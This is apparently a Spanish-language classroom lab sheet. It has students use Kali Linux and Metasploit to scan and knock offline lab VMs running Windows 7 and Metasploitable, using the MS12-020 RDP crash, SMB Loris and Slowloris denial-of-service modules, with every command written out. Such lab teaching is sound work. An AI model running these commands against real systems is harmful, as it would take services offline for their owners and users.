# Info

Debes utilizar un VM con Kali Linux y otro con Windows 7

## Actividad

**Windows 7**

1. Levante la máquina virtual Windows 7 provista por su profesor, con la interfaz de red en modo Red NAT
2. Visualice las propiedades del Equipo y haga click en la opción "Configuración de acceso remoto".
3. Seleccione la opción "Permitir conexiones de Asistencia remota" y Permitir las conexiones desde equipos…"
4. Instale su máquina virtual de Kali Linux con la interfaz de red en modo Red NAT
5. Realice un mapping de red a la máquina virtual Windows 7 y confirme que está abierto el puerto 3389 
	- `nmap {ip_win7}`
6. Realice un scanning de vulnerabilidades con el servidor Linux Nessus provisto por su profesor y confirme la existencia de la vulnerabilidad MS12-020 (Vulnerabilities in Remote Desktop Could Allow Remote Code Execution)
	- [Windows Learn - Microsoft Security Bulletin MS12-020 - Critical](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2012/ms12-020)
	- [CVE - 2012-0002](https://www.cve.org/CVERecord?id=CVE-2012-0002)
	- [NIST - CVE-2012-0002](https://nvd.nist.gov/vuln/detail/cve-2012-0002)
7. En [CVE](https://www.cve.org/) busca la informacion asociada a esa vulnerabilidad y responde
	- Codigo CVE:
	- Tipo de vulnerabilidad:
	- Sistemas Afectados:
	- Servicio Afectado:
	- Complejidad de ejecucion:
8. En Kali, inicia msfconsole y busca un exploit con el codigo de Microsoft
	- `msfconsole`
	- `search ms12-020`
9. Carga el exploit y configura la direccion IP de la victima y ejecuta el exploit
	- `use auxiliary/dos/windows/rdp/ms12_020_maxchannelids`
	- `set RHOST {ip_win7}`
	- `exploit`
10. Observa el VM Windows 7, ¿Cual fue el resultado de la operacion?
11. Compara el resultado con lo descrito en el sitio de CVE y confirme si fue el resultado esperado

**SMB Loris**

1. En Kali, configure la cantidad maxima de archivos que puede abrir
	- `ulimit -n 99999`
	- `ulimit -n` (revisa el estado configurado)
2. Ejecuta metasplot
	- `msfconsole`
3. Carga el auxiliar de la explotacion SMB Loris
	- `use auxiliary/dos/smb/smb_loris`
4. Configura la direccion IP de la maquina victima
	- `set rhost {ip_win7}`
5. Dentro de Win7, mide el uso de CPU y RAM
6. Vuelve a Kali, y ejecuta el exploit
	- `run`
7. Dentro de Win7, mide otra vez el uso de CPU y RAM

**Slowloris**

1. Con nmap, revisa si Metasploitable es vulnerable a Slowloris
	- `nmap --script http-slowloris-check {ip_metasploitable} -p 80`
2. Abre Metasploit y busca la vulnerabilidad
	- `msfconsole`
	- `search slowloris`
3. Carga el auxiliar y verifica las opciones
	- `use auxiliary/dos/http/slowloris`
	- `show options`
4. Configura la direccion IP de destino y ejecuta el exploit
	- `set rhost {ip_metasploit}`
	- `run`
5. Confirme si tiene conexion al servidor web de metasploitable